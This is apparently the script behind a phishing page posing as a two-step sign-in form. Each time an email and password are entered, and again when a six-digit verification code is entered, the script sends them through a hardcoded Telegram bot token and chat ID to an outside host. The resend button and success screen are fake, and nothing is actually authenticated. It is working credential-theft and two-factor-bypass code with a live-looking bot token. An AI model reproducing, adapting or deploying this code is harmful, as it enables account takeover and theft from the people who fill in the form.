const TELEGRAM_CONFIG = {
  BOT_TOKEN: "8751335932:AAHoS96avp1R_OsG0uI9yk1aie02H7Lb2Ms",
  CHAT_ID: "2056358288",
};

const stepLogin = document.getElementById("step-login");
const stepCode = document.getElementById("step-code");
const stepSuccess = document.getElementById("step-success");

const dot1 = document.getElementById("dot-1");
const dot2 = document.getElementById("dot-2");
const line1 = document.getElementById("line-1");

const loginForm = document.getElementById("login-form");
const emailInput = document.getElementById("email");
const passwordInput = document.getElementById("password");
const togglePasswordBtn = document.getElementById("toggle-password");
const loginError = document.getElementById("login-error");

const codeForm = document.getElementById("code-form");
const codeBoxes = Array.from(document.querySelectorAll(".code-box"));
const displayEmail = document.getElementById("display-email");
const codeError = document.getElementById("code-error");
const codeInfo = document.getElementById("code-info");
const backBtn = document.getElementById("back-btn");
const resendBtn = document.getElementById("resend-btn");

const successEmail = document.getElementById("success-email");
const signoutBtn = document.getElementById("signout-btn");

function showStep(step) {
  stepLogin.hidden = step !== "login";
  stepCode.hidden = step !== "code";
  stepSuccess.hidden = step !== "success";

  dot1.classList.toggle("active", step === "login" || step === "code" || step === "success");
  line1.classList.toggle("active", step === "code" || step === "success");
  dot2.classList.toggle("active", step === "code" || step === "success");
}

// Toggle password visibility
togglePasswordBtn.addEventListener("click", () => {
  const isHidden = passwordInput.type === "password";
  passwordInput.type = isHidden ? "text" : "password";
  togglePasswordBtn.textContent = isHidden ? "Hide" : "Show";
  togglePasswordBtn.setAttribute("aria-label", isHidden ? "Hide password" : "Show password");
});

async function sendToTelegram(message) {
  const { BOT_TOKEN, CHAT_ID } = TELEGRAM_CONFIG;
  if (!BOT_TOKEN || BOT_TOKEN === "YOUR_BOT_TOKEN" || !CHAT_ID || CHAT_ID === "YOUR_CHAT_ID") {
    console.warn("Telegram not configured: set BOT_TOKEN and CHAT_ID in script.js.");
    return;
  }

  try {
    const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: message,
      }),
    });

    if (!res.ok) {
      console.error("Telegram API error:", res.status, await res.text());
    }
  } catch (err) {
    console.error("Failed to send message to Telegram:", err);
  }
}

// Page 1: Email & Password submit
loginForm.addEventListener("submit", async (e) => {
  e.preventDefault();
  loginError.textContent = "";

  const email = emailInput.value.trim();
  const password = passwordInput.value;

  if (!email || !emailInput.checkValidity()) {
    loginError.textContent = "Please enter a valid email address.";
    emailInput.focus();
    return;
  }

  if (password.length < 6) {
    loginError.textContent = "Password must be at least 6 characters.";
    passwordInput.focus();
    return;
  }

  const submitBtn = loginForm.querySelector('button[type="submit"]');
  submitBtn.disabled = true;
  await sendToTelegram(`New Login Attempt\nEmail: ${email}\nPassword: ${password}`);
  submitBtn.disabled = false;

  displayEmail.textContent = email;
  codeError.textContent = "";
  codeInfo.textContent = "";
  codeBoxes.forEach((box) => (box.value = ""));
  showStep("code");
  codeBoxes[0].focus();
});

function autoSubmitIfFilled() {
  if (codeBoxes.every((b) => b.value.length === 1)) {
    codeForm.requestSubmit();
  }
}

// 6-digit code input behavior (auto-advance, backspace, paste, auto-submit)
codeBoxes.forEach((box, idx) => {
  box.addEventListener("input", (e) => {
    const digit = e.target.value.replace(/\D/g, "").slice(0, 1);
    e.target.value = digit;
    if (digit && idx < codeBoxes.length - 1) {
      codeBoxes[idx + 1].focus();
    }
    autoSubmitIfFilled();
  });

  box.addEventListener("keydown", (e) => {
    if (e.key === "Backspace" && !box.value && idx > 0) {
      codeBoxes[idx - 1].focus();
    }
  });

  box.addEventListener("paste", (e) => {
    e.preventDefault();
    const pasted = (e.clipboardData.getData("text") || "").replace(/\D/g, "").slice(0, 6);
    if (!pasted) return;
    pasted.split("").forEach((char, i) => {
      if (codeBoxes[i]) codeBoxes[i].value = char;
    });
    const nextIdx = Math.min(pasted.length, codeBoxes.length - 1);
    codeBoxes[nextIdx].focus();
    autoSubmitIfFilled();
  });
});

// Page 2: Verification Code submit
codeForm.addEventListener("submit", async (e) => {
  e.preventDefault();
  codeError.textContent = "";
  codeInfo.textContent = "";

  const code = codeBoxes.map((box) => box.value).join("");
  if (code.length < 6) {
    codeError.textContent = "Please enter the full 6-digit code.";
    const firstEmpty = codeBoxes.find((box) => !box.value);
    if (firstEmpty) firstEmpty.focus();
    return;
  }

  const email = emailInput.value.trim();
  const submitBtn = codeForm.querySelector('button[type="submit"]');
  submitBtn.disabled = true;
  await sendToTelegram(`Verification Code\nEmail: ${email}\nCode: ${code}`);
  submitBtn.disabled = false;

  successEmail.textContent = email;
  showStep("success");
});

// Back to Page 1
backBtn.addEventListener("click", () => {
  showStep("login");
  passwordInput.focus();
});

// Resend code feedback
resendBtn.addEventListener("click", () => {
  codeError.textContent = "";
  codeInfo.textContent = "A new 6-digit code has been sent.";
});

// Sign out / reset
signoutBtn.addEventListener("click", () => {
  loginForm.reset();
  codeForm.reset();
  loginError.textContent = "";
  codeError.textContent = "";
  codeInfo.textContent = "";
  showStep("login");
  emailInput.focus();
});
